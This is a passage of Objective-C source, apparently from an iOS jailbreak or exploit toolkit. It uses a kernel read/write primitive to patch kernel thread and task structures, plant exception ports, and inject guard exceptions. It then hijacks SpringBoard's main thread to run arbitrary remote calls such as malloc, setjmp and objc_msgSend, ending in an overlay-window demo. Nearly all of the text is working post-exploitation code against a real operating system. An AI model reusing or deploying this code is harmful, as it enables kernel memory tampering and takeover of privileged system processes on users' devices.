        krw_kwritebuf(dummyThread + RC_THREAD_MUTEX_DATA, &clear, 8);
        rc_mutex_wake_cancel(wake);
        pthread_cancel(callPt);
        RCBulkSessionBegin(NULL);
        return NO;
    }
    usleep(550000);

    // --- redirect the tro local (x27) in the blocked thread's saved state --
    // thread_set_exception_ports_internal keeps tro = get_thread_ro(dummy)
    // in x27 across the blocking lck_mtx_lock; struct arm_kernel_saved_state
    // stores x27 at kstackptr+0x40. Wait until the helper parks, then search
    // only its assigned 16,384-byte kernel stack. An early patch while the
    // helper is still running would be overwritten.
    uint64_t kstack = 0;
    uint64_t slot = 0;
    uint64_t savedTro = 0;
    BOOL needle = NO;
    for (int i = 0; i < 3 && !needle; i++) {
        if (i) usleep(200000);
        uint64_t ks = rc_stack_saved_state(callThread);
        if (!ks) continue;
        uint64_t currentDummyTro = rc_tro_of(dummyThread);
        if (!currentDummyTro) continue;
        kstack = ks;
        if (!slot) {
            slot = rc_find_spilled_tro(ks, dummyTro, currentDummyTro,
                                       &savedTro);
        }
        uint64_t reg = rc64_safe(ks + 0x40);
        uint64_t spilled = slot ? rc64_safe(slot) : 0;
        RCLog(@"install: iter %d kstack=%#llx x27=%#llx slot=%#llx "
              "spill=%#llx", i, ks, reg, slot, spilled);
        if (slot && spilled == savedTro &&
            rc_kptr_ok(rc_unpac_ptr(spilled))) {
            needle = YES;
        } else if (rc_matches_dummy_tro(reg, dummyTro, currentDummyTro)) {
            slot = ks + 0x40;
            savedTro = reg;
            needle = YES;
        }
    }
    BOOL patched = NO;
    if (needle) {
        patched = rc_patch_slot(slot, savedTro, targetTro);
        RCLog(@"install: slot after patch=%#llx", rc64_safe(slot));
    } else {
        RCLog(@"install: needle not on stack, skipping patch");
    }
    RCLog(@"install: patched=%d", patched);

    // --- release + kick + verify -------------------------------------------
    // The helper owns this mutex transition. Its low 32-bit word must contain
    // the dedicated owner's thread ID plus NEEDS_WAKEUP, and both 32-bit tail
    // fields must be zero. Only that fully parked state permits the ownerless
    // handoff below. A different value can mean the helper is still racing
    // into the lock, so changing it would leave an unowned waiter.
    uint64_t parkedQword = 0;
    BOOL parked = NO;
    for (unsigned attempt = 0; attempt < 3; ++attempt) {
        parkedQword = rc64_safe(dummyThread + RC_THREAD_MUTEX_DATA);
        uint32_t state = (uint32_t)parkedQword;
        uint32_t owner = state & 0x0fffffff;
        uint32_t flags = state & 0xf0000000;
        uint32_t tails = (uint32_t)(parkedQword >> 32);
        parked = owner == ownerCtid && flags == RC_LOCK_RELEASE && tails == 0;
        if (parked) break;
        usleep(20000);
    }
    RCLog(@"install: parked=%d mutex=%#llx", parked, parkedQword);
    if (!parked) {
        g_rcSessionUnsafe = 1;
        RCLog(@"install: helper did not reach the safe parked state");
        return NO;
    }

    // Replace the full 8-byte mutex word. Keeping the old waiter tail in its
    // upper 4 bytes makes the dedicated owner block instead of waking it.
    uint64_t relQword = RC_LOCK_RELEASE;
    int rr = -1;
    uint64_t relNow = 0;
    for (int attempt = 0; attempt < 4; attempt++) {
        rr = krw_kwritebuf(dummyThread + RC_THREAD_MUTEX_DATA, &relQword, 8);
        relNow = rc64_safe(dummyThread + RC_THREAD_MUTEX_DATA);
        if ((relNow & 0xffffffffULL) == RC_LOCK_RELEASE) break;
        usleep(100000);
    }
    kern_return_t kick = KERN_FAILURE;
    if ((relNow & 0xffffffffULL) == RC_LOCK_RELEASE) {
        RCLog(@"install: release verified, waking from owner thread");
        kick = rc_mutex_wake_issue(wake);
    } else {
        g_rcSessionUnsafe = 1;
        RCLog(@"install: release verify failed, skipping kick");
    }
    RCLog(@"install: release r=%d now=%#llx kick=%#x", rr, relNow, kick);
    if (kick != KERN_SUCCESS) g_rcSessionUnsafe = 1;
    if (slot) {
        RCLog(@"install: slot after kick=%#llx", rc64_safe(slot));
    }

    BOOL installed = NO;
    {
        // One proof read: the kernel stores the actions array pointer at
        // tro+0x30 while installing.  The guard exception that
        // rc_session_start waits for is the real end-to-end proof; keep the
        // transport footprint minimal because model loads are flaky.
        usleep(700000);
        uint64_t actionsPtr = rc64_safe(targetTro + RC_TRO_EXC_ACTIONS);
        BOOL actionsValid = rc_kptr_ok(actionsPtr);
        if (actionsValid) {
            uint64_t baPort = rc64_safe(actionsPtr +
                RC_EA_STRIDE * RC_EXC_BAD_ACCESS_TYPE + RC_EA_PORT);
            uint64_t gdPort = rc64_safe(actionsPtr +
                RC_EA_STRIDE * RC_EXC_GUARD_TYPE + RC_EA_PORT);
            // A NULL action port here is what the kernel later dereferences
            // in thread_set_exception_ports/memcpy; abort before arming a
            // guard rather than letting an unrelated process hit far=0.
            actionsValid = baPort != 0 && gdPort != 0 &&
                rc_kptr_ok(rc_unpac_ptr(baPort)) &&
                rc_kptr_ok(rc_unpac_ptr(gdPort)) &&
                rc_unpac_ptr(baPort) == rc_unpac_ptr(gdPort);
            RCLog(@"install: action ports bad_access=%#llx guard=%#llx "
                  "valid=%d", baPort, gdPort, actionsValid);
        }
        installed = patched && kick == KERN_SUCCESS && actionsValid;
        RCLog(@"install: actions ptr=%#llx installed=%d", actionsPtr,
              installed);
    }
    if (g_rcSessionUnsafe) return NO;
    sessionError = nil;
    if (!RCBulkSessionBegin(&sessionError)) {
        RCLog(@"install: bulk session restore failed: %@", sessionError);
        installed = NO;
    }
    return installed;
}

// --- guard injection -------------------------------------------------------

// A running thread points to its current cpu_data object. The object points
// back to the same active thread. Scan both bounded structures and accept only
// that two-way relationship. cpu_pending_ast is 28 bytes after active_thread
// in this XNU structure family.
static BOOL rc_find_cpu_ast(uint64_t thread, uint64_t *cpuData,
                            uint32_t *activeThread,
                            uint32_t *pendingAST)
{
    for (unsigned attempt = 0; attempt < 20; ++attempt) {
        for (uint32_t threadOffset = 0x180;
             threadOffset <= 0x220; threadOffset += 8) {
            uint64_t cpu = rc64_safe(thread + threadOffset);
            if (!rc_kptr_ok(cpu)) continue;
            for (uint32_t active = 0x20; active <= 0x50; active += 8) {
                if (rc64_safe(cpu + active) != thread) continue;
                *cpuData = cpu;
                *activeThread = active;
                *pendingAST = active + 0x1c;
                return YES;
            }
        }
        usleep(5000);
    }
    return NO;
}

static BOOL rc_inject_guard(uint64_t thread, uint64_t task)
{
    uint64_t q = rc64_safe(task + RC_TASK_EXC_GUARD - 4);
    uint32_t guard = (uint32_t)(q >> 32);
    RCLog(@"guard: task exc_guard=%#x q=%#llx", guard, q);
    if (!(guard & RC_TASK_EXC_GUARD_MP_DELIVER)) {
        // Set MP_DELIVER with an atomic unsigned-max qword store: adding a
        // bit only increases the value, so no transient zero is needed and
        // the neighbouring 32-bit field is preserved exactly.
        uint64_t nq = q | ((uint64_t)RC_TASK_EXC_GUARD_MP_DELIVER << 32);
        int r = krw_kmax64(task + RC_TASK_EXC_GUARD - 4, nq);
        uint32_t now = rc32_safe(task + RC_TASK_EXC_GUARD);
        RCLog(@"guard: exc_guard set-deliver r=%d now=%#x", r, now);
        if (r != 0 || !(now & RC_TASK_EXC_GUARD_MP_DELIVER)) return NO;
    }

    uint64_t code = ((uint64_t)RC_GUARD_TYPE_MACH_PORT << 61) |
                    ((uint64_t)RC_GUARD_EXC_NON_FATAL << 32) |
                    0x4141;
    // Fill the guard info first, then arm the AST last.  ast (0x424) is the
    // high half of the qword at 0x420; adding the bit only increases the
    // value, so an atomic max stores it without touching the field at 0x420.
    int wc = krw_kwritebuf(thread + RC_THREAD_EXC_CODE, &code, 8);
    int ws = krw_kwritebuf(thread + RC_THREAD_EXC_SUBCODE, &(uint64_t){0}, 8);
    // os_reason (low32) + exception_type (high32).  The H12 max carrier
    // rejects a value whose high plane is zero (the writebuf os_reason write
    // failed with the gate left at OS_REASON_INVALID, so mach_exception_ast
    // silently dropped the guard).  Write both planes nonzero through the
    // max carrier: os_reason=OS_REASON_GUARD, exception_type=EXC_GUARD, the
    // same pair thread_guard_violation uses.
    uint64_t osType = ((uint64_t)RC_EXC_GUARD_TYPE << 32) |
                      (uint64_t)RC_OS_REASON_GUARD;
    int wo = krw_kmax64(thread + RC_THREAD_EXC_OSREASON, osType);
    RCLog(@"guard: info w=%d/%d/%d reason=%u type=%u code=%#llx sub=%#llx",
          wc, ws, wo, rc32_safe(thread + RC_THREAD_EXC_OSREASON),
          rc32_safe(thread + RC_THREAD_EXC_OSREASON + 4),
          rc64_safe(thread + RC_THREAD_EXC_CODE),
          rc64_safe(thread + RC_THREAD_EXC_SUBCODE));
    // Set AST_MACH_EXCEPTION on the thread and propagate it to the live CPU's
    // pending mask. Without the CPU kick, a userspace-spinning thread does not
    // run ast_taken and does not deliver the guard.
    // Atomic unsigned-max on the qword below ast / pending_ast: ORing in the
    // high half only ever increases the value, so the carrier stores it
    // without a transient zero of the neighbouring active/ipc_active bits
    // (a forced zero+max there could make exception_deliver drop the guard).
    uint64_t astQ = rc64_safe(thread + RC_THREAD_AST - 4);
    uint64_t astNq = astQ | ((uint64_t)RC_AST_MACH_EXCEPTION << 32);
    // Atomic unsigned-max qword OR: the astcarrier test proved this lands a
    // high-half-only change (q=0x6003000000 -> 0x106003000000) without a
    // transient zero and without a read-back that races the target's own
    // AST consumption (the exact/writebuf route fails verification there).
    int r = krw_kmax64(thread + RC_THREAD_AST - 4, astNq);
    BOOL kicked = NO;
    uint64_t cpuData = 0, pendQ = 0, pendNq = 0;
    uint32_t activeThread = 0, pendingAST = 0;
    uint32_t pending = 0, pendingNew = 0;
    if (rc_find_cpu_ast(thread, &cpuData, &activeThread, &pendingAST)) {
        pendQ = rc64_safe(cpuData + pendingAST - 4);
        pending = (uint32_t)(pendQ >> 32);
        pendingNew = pending | RC_AST_MACH_EXCEPTION;
        pendNq = pendQ | ((uint64_t)RC_AST_MACH_EXCEPTION << 32);
        int pr = krw_kmax64(cpuData + pendingAST - 4, pendNq);
        kicked = (pr == 0);
    }
    (void)pendingNew;
    // The spinning target can consume the AST (and clear it) between the
    // carrier store and this read-back, so the observed ast is not a success
    // condition.  The exception message on our port is.
    uint32_t ast = rc32_safe(thread + RC_THREAD_AST);
    RCLog(@"guard: ast=%#x r=%d cpu=%#llx active=%#llx pend=%#x kicked=%d "
          "code=%#llx", ast, r, cpuData,
          rc_kptr_ok(cpuData) ? rc64_safe(cpuData + activeThread) : 0,
          pending, kicked, code);
    return r == 0;
}

// --- exception session -----------------------------------------------------

typedef struct {
    mach_port_t exPort;
    uint64_t thread;
    uint64_t tro;
    uint64_t task;
    rc_thread_state64 original;   // state to restore
    BOOL haveOriginal;
    // The exception whose reply we are holding.  Keeping the fault pending
    // and answering it with the *next* call removes the park round-trip:
    // one reply, one fault and one TH_IN_MACH_EXCEPTION clear per call
    // instead of two.
    rc_exception_message pending;
    BOOL havePending;
} rc_session;

static BOOL rc_wait_exception(mach_port_t port, rc_exception_message *exc,
                              int timeoutMs)
{
    memset(exc, 0, sizeof(*exc));
    kern_return_t kr = mach_msg(&exc->Head, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0,
        RC_EXCEPTION_MSG_SIZE, port, timeoutMs, MACH_PORT_NULL);
    if (kr != KERN_SUCCESS) {
        RCLog(@"wait exception kr=%#x (%s)", kr, mach_error_string(kr));
        return NO;
    }
    RCLog(@"exception type=%u code=%#llx,%#llx pc=%#llx lr=%#llx "
          "sp=%#llx x0=%#llx flags=%#x", exc->exception, exc->codeFirst,
          exc->codeSecond, exc->threadState.__pc, exc->threadState.__lr,
          exc->threadState.__sp, exc->threadState.__x[0],
          exc->threadState.__flags);
    return YES;
}

static void rc_reply(rc_exception_message *exc, rc_thread_state64 *state)
{
    rc_thread_state64 st = *state;
    st.__flags = 0;
    rc_reply_with_state(exc, &st);
}

// Start a session: install actions, inject the guard, and park the target on
// an unmapped PC so every call begins with a pending BAD_ACCESS.  The task is
// passed in explicitly (proc_task of the owning process) so the guard write
// never depends on the thread_ro layout.
static BOOL rc_session_start(rc_session *s, uint64_t thread, uint64_t tro,
                             uint64_t task)
{
    memset(s, 0, sizeof(*s));
    s->thread = thread;
    s->tro = tro;
    s->task = task;
    // Platform tasks (SpringBoard) enforce PAC on exception-reply state.
    // Disable user JOP on the target thread first: this is safe to attempt
    // before any exception is armed, and on failure we abort with the target
    // untouched instead of delivering a guard we cannot answer.
    if (!rc_target_disable_user_jop(thread)) {
        RCLog(@"session: target JOP disable failed; aborting before guard");
        return NO;
    }
    s->exPort = rc_create_exception_port();
    if (!s->exPort) return NO;
    if (!rc_install_actions(thread, tro, s->exPort)) return NO;

    uint64_t troTask = rc64_safe(tro + RC_TRO_TASK);
    uint64_t arr = rc64_safe(tro + RC_TRO_EXC_ACTIONS);
    RCLog(@"session: task=%#llx tro_task@0x28=%#llx actions=%#llx", task,
          troTask, arr);
    BOOL actionsOK = rc_kptr_ok(arr);
    if (actionsOK) {
        for (int ty = 0; ty < 2; ty++) {
            int t = ty == 0 ? RC_EXC_BAD_ACCESS_TYPE : RC_EXC_GUARD_TYPE;
            uint64_t ea = arr + RC_EA_STRIDE * t;
            uint64_t portRaw = rc64_safe(ea + RC_EA_PORT);
            RCLog(@"session: action[%d] port=%#llx flavor=%u behavior=%#x "
                  "priv=%u hard=%u", t, rc_unpac_ptr(portRaw),
                  rc32_safe(ea + RC_EA_FLAVOR), rc32_safe(ea + RC_EA_BEHAVIOR),
                  rc32_safe(ea + 0x10), rc32_safe(ea + 0x14));
            if (!rc_kptr_ok(rc_unpac_ptr(portRaw))) actionsOK = NO;
        }
    }
    if (!task || !actionsOK || (troTask && troTask != task)) {
        RCLog(@"session: refusing guard injection, actions/task mismatch");
        return NO;
    }
    if (!rc_inject_guard(thread, task)) return NO;

    rc_exception_message exc;
    // The AST fires on the thread's next return to userspace.
    if (!rc_wait_exception(s->exPort, &exc, 10000)) return NO;
    if (exc.exception != RC_EXC_GUARD_TYPE) {
        RCLog(@"session: unexpected exception %u", exc.exception);
        rc_reply(&exc, &exc.threadState);
        return NO;
    }
    s->original = exc.threadState;
    s->haveOriginal = YES;
    // Hold this guard: the thread stays blocked in exception_deliver until
    // the first call answers it directly.  This is the same wait as a park,
    // without the extra fault/reply pair (and its exact-zero clear).
    s->pending = exc;
    s->havePending = YES;
    RCLog(@"session: ready (guard held), original pc=%#llx sp=%#llx",
          s->original.__pc, s->original.__sp);
    return YES;
}

// Re-arm the session after a stop(): the exception action installed by
// rc_session_start still points at s->exPort, so only the guard is injected
// again.  This lets a watchdog-monitored main thread return to its run loop
// and check in between batches of remote calls; without it, watchdogd kills
// SpringBoard after 60 seconds without a checkin.
static BOOL rc_session_resume(rc_session *s)
{
    if (!s->exPort || !s->thread || !s->task || s->havePending) return NO;
    if (!rc_inject_guard(s->thread, s->task)) return NO;
    rc_exception_message exc;
    if (!rc_wait_exception(s->exPort, &exc, 10000)) return NO;
    if (exc.exception != RC_EXC_GUARD_TYPE) {
        RCLog(@"session: resume unexpected exception %u", exc.exception);
        rc_reply(&exc, &exc.threadState);
        return NO;
    }
    s->original = exc.threadState;
    s->haveOriginal = YES;
    s->pending = exc;
    s->havePending = YES;
    RCLog(@"session: resumed (guard held), original pc=%#llx sp=%#llx",
          s->original.__pc, s->original.__sp);
    return YES;
}

// One remote call.  Consumes the parked fault, runs fn with up to 8 args,
// captures the return value and re-parks the thread.
// Core remote call.  data19, when given, overwrites x19..x28 in the reply
// state; setjmp(env) stores exactly those registers at env+0x00..0x47 (the
// x19..x28 slots are stored raw), which is how short argument data (UTF-8
// keys, image names) is planted in the target without any memory-write
// primitive.
static uint64_t rc_session_call_core(rc_session *s, uint64_t fn,
                                     const uint64_t *args, int nargs,
                                     const uint64_t *data19, int ndata,
                                     int timeoutMs)
{
    if (!s->havePending) {
        if (!rc_wait_exception(s->exPort, &s->pending, timeoutMs)) return 0;
        s->havePending = YES;
    }
    rc_exception_message exc = s->pending;
    s->havePending = NO;
    rc_thread_state64 st = exc.threadState;
    for (int i = 0; i < nargs && i < 8; i++) st.__x[i] = args[i];
    for (int i = 0; i < ndata && i < 10; i++) st.__x[19 + i] = data19[i];
    uint64_t pc = rc_callable_address(fn);
    st.__pc = pc;
    st.__lr = RC_FAKE_LR;
    if (!rc_target_clear_in_mach_exception(s->thread)) {
        RCLog(@"call: cannot clear TH_IN_MACH_EXCEPTION; aborting call");
        return 0;
    }
    rc_reply(&exc, &st);

    rc_exception_message exc2;
    if (!rc_wait_exception(s->exPort, &exc2, timeoutMs)) return 0;
    s->pending = exc2;
    s->havePending = YES;
    uint64_t ret = exc2.threadState.__x[0];
    BOOL clean = ((exc2.threadState.__pc & 0xFFFFFFFFFFULL) == RC_FAKE_LR);
    RCLog(@"call: fn=%#llx ret=%#llx pc=%#llx%s", pc, ret,
          exc2.threadState.__pc, clean ? "" : " (unexpected fault)");
    return ret;
}

static uint64_t rc_session_call(rc_session *s, uint64_t fn, const uint64_t *args,
                                int nargs, int timeoutMs)
{
    return rc_session_call_core(s, fn, args, nargs, NULL, 0, timeoutMs);
}

static uint64_t rc_session_call_data(rc_session *s, uint64_t fn,
                                     const uint64_t *args, int nargs,
                                     const uint64_t *data19, int ndata,
                                     int timeoutMs)
{
    return rc_session_call_core(s, fn, args, nargs, data19, ndata, timeoutMs);
}

// Restore the thread's original state (consumes the pending parked fault).
// The state is passed back verbatim, flags included: the delivered flags
// carry the kernel-signing/user-diversifier bits that make the real PC/LR
// (in particular a possible IB-signed LR) round-trip correctly.
static void rc_session_stop(rc_session *s, int timeoutMs)
{
    if (!s->havePending) {
        if (!rc_wait_exception(s->exPort, &s->pending, timeoutMs)) return;
        s->havePending = YES;
    }
    if (!rc_target_clear_in_mach_exception(s->thread)) {
        RCLog(@"session: cannot clear TH_IN_MACH_EXCEPTION; not restoring");
        return;
    }
    rc_reply_with_state(&s->pending, &s->original);
    s->havePending = NO;
    RCLog(@"session: restored pc=%#llx flags=%#x", s->original.__pc,
          s->original.__flags);
}

// --- remote memory + SpringBoard UI demo -----------------------------------

static uint64_t g_rcMsgSend;
#define RC_CLASS_CACHE 16
static uint64_t g_rcClassCache[RC_CLASS_CACHE];
static const char *g_rcClassNames[RC_CLASS_CACHE];
static int g_rcClassCount;

static uint64_t rc_nsclass(const char *name)
{
    extern Class objc_getClass(const char *);
    static int loaded;
    if (!loaded) {
        dlopen("/System/Library/Frameworks/Foundation.framework/Foundation",
               RTLD_NOW);
        dlopen("/System/Library/Frameworks/UIKit.framework/UIKit", RTLD_NOW);
        dlopen("/System/Library/Frameworks/QuartzCore.framework/QuartzCore",
               RTLD_NOW);
        loaded = 1;
    }
    for (int i = 0; i < g_rcClassCount; i++) {
        if (!strcmp(g_rcClassNames[i], name)) return g_rcClassCache[i];
    }
    uint64_t c = (uint64_t)(uintptr_t)objc_getClass(name);
    RCLog(@"class %s = %#llx", name, c);
    if (c && g_rcClassCount < RC_CLASS_CACHE) {
        g_rcClassCache[g_rcClassCount] = c;
        g_rcClassNames[g_rcClassCount] = name;
        g_rcClassCount++;
    }
    return c;
}

static uint64_t rc_sell(const char *name)
{
    extern SEL sel_registerName(const char *);
    union { SEL selector; uintptr_t raw; } value = {
        .selector = sel_registerName(name),
    };
    return value.raw;
}

// objc_msgSend(receiver, selector, arg1..arg4) in the target process.
static uint64_t rc_msg(rc_session *s, uint64_t recv, const char *sel,
                       int nargs, uint64_t a1, uint64_t a2, uint64_t a3,
                       uint64_t a4)
{
    uint64_t args[8] = { recv, rc_sell(sel), a1, a2, a3, a4, 0, 0 };
    uint64_t r = rc_session_call(s, g_rcMsgSend, args, 2 + nargs, 8000);
    RCLog(@"msg %s -> %#llx (nargs=%d)", sel, r, nargs);
    return r;
}

// --- SpringBoard overlay demo ----------------------------------------------
//
// Argument data is planted with setjmp(): the exception reply controls
// x19..x28, and setjmp stores exactly those registers raw at env+0x00..0x47,
// so each setjmp call writes 80 controlled bytes into the target.  Double
// arguments (CGFloat / CFTimeInterval) are produced by difftime(), whose
// return value stays in d0 across the exception round trip.

#define RC_SPILL_BYTES   80
#define RC_SPILL_STRIDE  0x50
#define RC_TABLE_MAX     0x140
#define RC_PHASE_PAUSE_US (12 * 1000 * 1000ULL)

// Verify the exact-zero and max ANE write graphs against a scratch kernel
// qword owned by a suspended thread of this process before any cross-process
// write.  The legacy RemoteCall chain assumes that krw_kwrite64_exact(addr, 0)
// stores a literal zero and that krw_kmax64 stores the requested value; on an
// unverified SoC a wrong graph can clear an adjacent kernel pointer and cause
// an asynchronous data abort (far=0) in an unrelated process.  This probe
// touches only our own suspended thread's lck_mtx_data word and restores it.
static BOOL rc_write_graph_self_test(void)
{
    void *entry = dlsym(RTLD_DEFAULT, "getpid");
    if (!entry) return NO;
    pthread_t dummyPt = NULL;
    if (pthread_create_suspended_np(&dummyPt, NULL,
            (void *(*)(void *))entry, NULL) != 0) {
        RCLog(@"write-graph: cannot create suspended probe thread");
        return NO;
    }
    uint64_t thread = rc_thread_by_port(pthread_mach_thread_np(dummyPt));
    if (!thread) {
        RCLog(@"write-graph: cannot resolve probe thread");
        pthread_cancel(dummyPt);
        return NO;
    }
    uint64_t addr = thread + RC_THREAD_MUTEX_DATA;
    uint64_t orig = 0;
    if (!rc_read_safe(addr, &orig, 8)) {
        RCLog(@"write-graph: cannot read probe qword");
        pthread_cancel(dummyPt);
        return NO;
    }
    int r0 = krw_kwrite64_exact(addr, 0);
    uint64_t q0 = 0;
    BOOL read0 = rc_read_safe(addr, &q0, 8);
    uint64_t probe = (1ULL << 32) | 0x17ULL;
    int r1 = krw_kmax64(addr, probe);
    uint64_t q1 = 0;
    BOOL read1 = rc_read_safe(addr, &q1, 8);
    int r2 = krw_kwritebuf(addr, &orig, 8);
    uint64_t q2 = 0;
    BOOL read2 = rc_read_safe(addr, &q2, 8);
    BOOL zeroOK = (r0 == 0 && read0 && q0 == 0);
    BOOL maxOK = (r1 == 0 && read1 && q1 == probe);
    BOOL restoreOK = (r2 == 0 && read2 && q2 == orig);
    RCLog(@"write-graph: orig=%#llx zero=%d(q=%#llx r=%d) "
          "max=%d(q=%#llx r=%d) restore=%d(q=%#llx r=%d) ok=%d",
          orig, zeroOK, q0, r0, maxOK, q1, r1, restoreOK, q2, r2,
          zeroOK && maxOK && restoreOK);
    pthread_cancel(dummyPt);
    return zeroOK && maxOK && restoreOK;
}

int rc_run(void (^progress)(NSInteger stage))
{
    int ok = 0;
    RCLog(@"demo start");
    // Fail-closed gate: the legacy path's exact/max ANE write graphs and
    // exception-port install chain are only valid for the H12 layout it was
    // tuned against. Never enter the write phase on an unverified SoC.
    NSString *optIn = [NSHomeDirectory() stringByAppendingPathComponent:
        @"Documents/EnableLegacyRemoteCall"];
    if (![[NSFileManager defaultManager] fileExistsAtPath:optIn]) {
        RCLog(@"demo: legacy RemoteCall gated off (no opt-in marker)");
        return -1;
    }
    if (!rc_write_graph_self_test()) {
        RCLog(@"demo: ANE write graph self-test failed; refusing cross-process writes");
        return -1;
    }
    KRWRemoteCallStackLayout stackLayout = {0};
    if (krw_remotecall_stack_layout(&stackLayout) != 0) {
        RCLog(@"demo: legacy RemoteCall stack layout unavailable");
        return -1;
    }
    jbinfo_initialize_boot_constants();
    if (progress) progress(0);

    pid_t livePid = RCDemoPIDForName("SpringBoard");
    uint64_t proc = rc_proc_by_name("SpringBoard");
    if (!proc) {
        RCLog(@"demo: SpringBoard not found");
        return -1;
    }
    uint64_t task = proc_task(proc);
    uint32_t pid = rc32_safe(proc + RC_LAYOUT->proc_pid);
    uint64_t threads[16];
    int n = rc_task_threads2(task, threads, 16);
    uint64_t thread = n > 0 ? threads[0] : 0;
    uint64_t tro = thread ? rc_tro_of(thread) : 0;
    RCLog(@"demo: proc=%#llx task=%#llx pid=%u threads=%d tro=%#llx",
          proc, task, pid, n, tro);
    if (n < 1 || !tro || pid != (uint32_t)livePid ||
        RCDemoPIDForName("SpringBoard") != livePid) return -1;

    g_rcMsgSend = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "objc_msgSend");
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t memsetFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "memset");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn) setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_setjmp");
    uint64_t difftimeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "difftime");
    uint64_t atofFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "atof");
    RCLog(@"demo: setjmp=%#llx difftime=%#llx atof=%#llx", setjmpFn,
          difftimeFn, atofFn);
    if (!g_rcMsgSend || !mallocFn || !memsetFn || !setjmpFn || !difftimeFn ||
        !atofFn) {
        return -1;
    }

    // Shared-cache constants/classes.  The linear timing function name is a
    // CFString object in the shared cache, valid in the target too.
    void *linearSym = dlsym(RTLD_DEFAULT, "kCAMediaTimingFunctionLinear");
    uint64_t linearName = linearSym ? *(uint64_t *)linearSym : 0;

    uint64_t appCls = rc_nsclass("UIApplication");
    uint64_t winCls = rc_nsclass("UIWindow");
    uint64_t imgCls = rc_nsclass("UIImage");
    uint64_t ivCls = rc_nsclass("UIImageView");
    uint64_t cfgCls = rc_nsclass("UIImageSymbolConfiguration");
    uint64_t strCls = rc_nsclass("NSString");
    uint64_t numCls = rc_nsclass("NSNumber");
    uint64_t animCls = rc_nsclass("CABasicAnimation");
    uint64_t timingCls = rc_nsclass("CAMediaTimingFunction");
    if (!appCls || !winCls || !imgCls || !ivCls || !strCls || !numCls ||
        !animCls) {
        RCLog(@"demo: class resolution failed");
        return -1;
    }

    // String table: the @2x logo's absolute path plus animation keys.
    NSString *imgPath =
        [[NSBundle mainBundle] pathForResource:@"revealer_squircle"
                                        ofType:@"png"];
    if (!imgPath.length) {
        RCLog(@"demo: revealer_squircle.png missing from the app bundle");
        return -1;
    }
    char table[RC_TABLE_MAX] = {0};
    size_t len = 0;
    const char *path = imgPath.fileSystemRepresentation;
    size_t pathLen = strlen(path) + 1;
    if (pathLen >= RC_TABLE_MAX) return -1;
    memcpy(table, path, pathLen);
    len = pathLen;
    size_t offKeyX = len;
    strcpy(table + len, "position.x"); len += sizeof("position.x");
    size_t offKeyY = len;
    strcpy(table + len, "position.y"); len += sizeof("position.y");
    size_t offKeyBX = len;
    strcpy(table + len, "x"); len += sizeof("x");
    size_t offKeyBY = len;
    strcpy(table + len, "y"); len += sizeof("y");
    size_t offDurX = len;
    strcpy(table + len, "2.4"); len += sizeof("2.4");
    size_t offDurY = len;
    strcpy(table + len, "3.2"); len += sizeof("3.2");
    size_t offStar = len;
    strcpy(table + len, "star.fill"); len += sizeof("star.fill");
    if (len > RC_TABLE_MAX) return -1;
    int spills = (int)((len + RC_SPILL_BYTES - 1) / RC_SPILL_BYTES);
    RCLog(@"demo: table=%zu bytes spills=%d path=%s", len, spills, path);

    rc_session s;
    if (!rc_session_start(&s, thread, tro, task)) {
        RCLog(@"demo: session start failed");
        return -1;
    }
    if (progress) progress(1);

    // ---- phase 1: scratch buffer, planted strings, overlay window ----
    uint64_t buf = rc_session_call(&s, mallocFn, (uint64_t[]){0x400}, 1, 8000);
    RCLog(@"demo: remote buf=%#llx", buf);
    if (!buf) goto out;
    rc_session_call(&s, memsetFn, (uint64_t[]){buf, 0, 0x400}, 3, 8000);
    for (int i = 0; i < spills; i++) {
        uint64_t data[10] = {0};
        size_t chunk = len - (size_t)i * RC_SPILL_BYTES;
        if (chunk > RC_SPILL_BYTES) chunk = RC_SPILL_BYTES;
        memcpy(data, table + (size_t)i * RC_SPILL_BYTES, chunk);
        rc_session_call_data(&s, setjmpFn,
            (uint64_t[]){buf + (uint64_t)i * RC_SPILL_STRIDE}, 1, data, 10,
            8000);
    }

    uint64_t app = rc_msg(&s, appCls, "sharedApplication", 0, 0, 0, 0, 0);
    uint64_t wins = rc_msg(&s, app, "windows", 0, 0, 0, 0, 0);
    uint64_t host = rc_msg(&s, wins, "firstObject", 0, 0, 0, 0, 0);
    uint64_t scene = host ? rc_msg(&s, host, "windowScene", 0, 0, 0, 0, 0) : 0;
    RCLog(@"demo: app=%#llx windows=%#llx host=%#llx scene=%#llx", app,
          wins, host, scene);
    if (!scene) goto out;
    uint64_t win = rc_msg(&s, winCls, "alloc", 0, 0, 0, 0, 0);
    win = rc_msg(&s, win, "initWithWindowScene:", 1, scene, 0, 0, 0);
    if (!win) goto out;
    rc_session_call(&s, difftimeFn, (uint64_t[]){1000000, 0}, 2, 8000);
    rc_msg(&s, win, "setWindowLevel:", 0, 0, 0, 0, 0);
    rc_msg(&s, win, "setUserInteractionEnabled:", 1, 0, 0, 0, 0);
    RCLog(@"demo: phase 1 done, restoring for run-loop checkin");
    rc_session_stop(&s, 8000);
    usleep(RC_PHASE_PAUSE_US);
    if (!rc_session_resume(&s)) goto out;
    if (progress) progress(2);

    // ---- phase 2: image view ----
    uint64_t pathStr = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                              buf, 0, 0, 0);
    uint64_t img = pathStr ?
        rc_msg(&s, imgCls, "imageWithContentsOfFile:", 1, pathStr, 0, 0, 0) : 0;
    if (!img) {
        // Sandbox could not read the bundle: fall back to an SF Symbol so the
        // demo still proves the chain end to end.
        uint64_t sfName = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                                 buf + offStar, 0, 0, 0);
        uint64_t symCfg = 0;
        if (cfgCls) {
            rc_session_call(&s, difftimeFn, (uint64_t[]){100, 0}, 2, 8000);
            symCfg = rc_msg(&s, cfgCls, "configurationWithPointSize:", 0,
                            0, 0, 0, 0);
        }
        img = symCfg ?
            rc_msg(&s, imgCls, "systemImageNamed:withConfiguration:", 2,
                   sfName, symCfg, 0, 0) :
